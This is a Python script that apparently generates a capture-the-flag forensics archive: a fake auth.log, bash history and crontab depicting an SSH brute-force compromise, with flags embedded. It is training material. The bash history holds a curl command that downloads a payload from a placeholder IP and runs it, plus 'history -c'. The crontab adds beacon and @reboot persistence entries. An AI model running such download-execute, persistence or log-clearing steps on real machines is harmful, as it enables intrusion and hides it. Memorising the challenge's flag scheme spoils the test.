#!/usr/bin/env python3
"""
Generates linux_triage.zip -- three real, plain-text Linux forensic
artifacts (auth.log, .bash_history, crontab -l output) -- for
afterimage-veteran-authlog.

These are genuinely real log/file formats (standard syslog-style
auth.log lines, a real bash HISTTIMEFORMAT-less history file, real
crontab syntax) -- not a simulation of one. A couple of the "note"
fields below are a documented simplification (same convention as the
EventLog tier's CaseNote fields): a few auth.log lines carry a
bracketed `[case:...]` tag, and a couple of bash_history/crontab
lines carry a shell comment -- both are things a real log line /
real shell history genuinely can contain (sshd logs arbitrary
trailing text already; bash_history records comments verbatim, cron
comments are standard syntax), just repurposed here to hold this
box's flags at specific, identifiable points in the incident.

Ten genuine forensic artifacts, matching the 10 scoring flags:
  1  auth.log: the first failed SSH login in the brute-force burst.
  2  auth.log: a threshold-exceeded note after repeated failures.
  3  auth.log: the successful login that ends the burst -- the
     compromised account.
  4  auth.log: the sudo privilege-escalation line right after.
  5  .bash_history: the curl command that downloads the payload
     (flag is in the URL path).
  6  .bash_history: the comment on the line that makes it executable.
  7  crontab: the first persistence entry's comment.
  8  crontab: a second, @reboot persistence entry's comment.
  9  auth.log: a new SSH key being added -- a second persistence
     mechanism.
 10  .bash_history: the attacker's own history-clearing attempt, the
     LAST command in the file.
"""
import os
import sys
import zipfile

sys.path.insert(0, os.path.dirname(__file__))
from generate_flags import flag_for  # noqa: E402

HOST = "web01"
ATTACKER_IP = "198.51.100.77"


def build_auth_log(secret: str) -> str:
    lines = []
    t_base = 0  # relative seconds, rendered below

    def ts(offset):
        # Fixed, deterministic syslog-style timestamp (no real date
        # math needed for this box -- plain fixed strings are fine
        # and keep ordering obvious).
        m, s = divmod(offset, 60)
        return f"Dec 20 03:{14 + m:02d}:{s:02d}"

    pid = 20100
    off = 0

    # Decoys: a couple of ordinary, legitimate logins earlier in the day.
    lines.append(f"{ts(off)} {HOST} sshd[{pid}]: Accepted publickey for alice from 10.10.0.21 port 55210 ssh2: ED25519 SHA256:abcluckydecoyfingerprint")
    pid += 1
    off += 5
    lines.append(f"{ts(off)} {HOST} sshd[{pid}]: pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)")
    pid += 1
    off += 400

    # Brute-force burst: 7 failed logins against "deploy" from the
    # attacker IP, a few seconds apart.
    usernames = ["admin", "test", "oracle", "ubuntu", "support", "deploy", "deploy"]
    f1 = flag_for(secret, 1)
    for i, user in enumerate(usernames):
        off += 4
        lines.append(f"{ts(off)} {HOST} sshd[{pid}]: Failed password for invalid user {user} from {ATTACKER_IP} port 41{200+i} ssh2")
        pid += 1
        if i == 0:
            lines.append(f"{ts(off)} {HOST} latchkey-ids[1]: first-contact brute-force attempt from {ATTACKER_IP} [case:{f1}]")

    # Flag 2: threshold-exceeded note.
    f2 = flag_for(secret, 2)
    off += 2
    lines.append(f"{ts(off)} {HOST} latchkey-ids[1]: brute-force threshold exceeded for user deploy from {ATTACKER_IP} [case:{f2}]")

    # Flag 3: the successful login -- "deploy" is the compromised account.
    f3 = flag_for(secret, 3)
    off += 6
    lines.append(f"{ts(off)} {HOST} sshd[{pid}]: Accepted password for deploy from {ATTACKER_IP} port 41299 ssh2 [case:{f3}]")
    pid += 1
    off += 1
    lines.append(f"{ts(off)} {HOST} sshd[{pid}]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)")
    pid += 1

    # Flag 4: sudo privilege escalation.
    f4 = flag_for(secret, 4)
    off += 30
    lines.append(f"{ts(off)} {HOST} sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash [case:{f4}]")

    off += 600

    # Flag 9: a new SSH key added to authorized_keys -- second persistence path.
    f9 = flag_for(secret, 9)
    off += 5
    lines.append(f"{ts(off)} {HOST} latchkey-ids[1]: new public key appended to deploy's authorized_keys [case:{f9}]")

    off += 20
    lines.append(f"{ts(off)} {HOST} sshd[{pid}]: Received disconnect from {ATTACKER_IP} port 41299:11: disconnected by user")

    return "\n".join(lines) + "\n"


def build_bash_history(secret: str) -> str:
    lines = [
        "whoami",
        "id",
        "cat /etc/os-release",
    ]

    f5 = flag_for(secret, 5)
    hex5 = f5[len("HLC{"):-1]
    lines.append(f"curl -s -o /tmp/.sysupdate http://203.0.113.9/payload/{hex5}.sh")

    f6 = flag_for(secret, 6)
    lines.append(f"chmod +x /tmp/.sysupdate  # {f6}")
    lines.append("/tmp/.sysupdate --install")
    lines.append("crontab -l")

    f10 = flag_for(secret, 10)
    lines.append(f"history -c  # cleanup attempt {f10}")

    return "\n".join(lines) + "\n"


def build_crontab(secret: str) -> str:
    lines = [
        "# DO NOT EDIT THIS FILE - edit the master and reinstall.",
        "# (/tmp/crontab.XXXXXX installed on Thu Dec 18 09:00:00 2025)",
        "# (Cron version V5.0)",
        "0 2 * * * /usr/local/bin/nightly-backup.sh",
    ]

    f7 = flag_for(secret, 7)
    lines.append(f"*/5 * * * * /tmp/.sysupdate --beacon  # {f7}")

    f8 = flag_for(secret, 8)
    lines.append(f"@reboot /tmp/.sysupdate --install  # {f8}")

    return "\n".join(lines) + "\n"


def build(secret: str, out_dir: str):
    os.makedirs(out_dir, exist_ok=True)
    auth_log = build_auth_log(secret)
    bash_history = build_bash_history(secret)
    crontab = build_crontab(secret)

    zip_path = os.path.join(out_dir, "linux_triage.zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("auth.log", auth_log)
        zf.writestr(".bash_history", bash_history)
        zf.writestr("crontab.txt", crontab)

    return zip_path


if __name__ == "__main__":
    secret = os.environ.get("CTF_SECRET")
    if not secret:
        print("CTF_SECRET not set", file=sys.stderr)
        sys.exit(1)
    out_dir = sys.argv[1] if len(sys.argv) > 1 else "."
    path = build(secret, out_dir)
    print(f"Wrote {path} ({os.path.getsize(path)} bytes)")
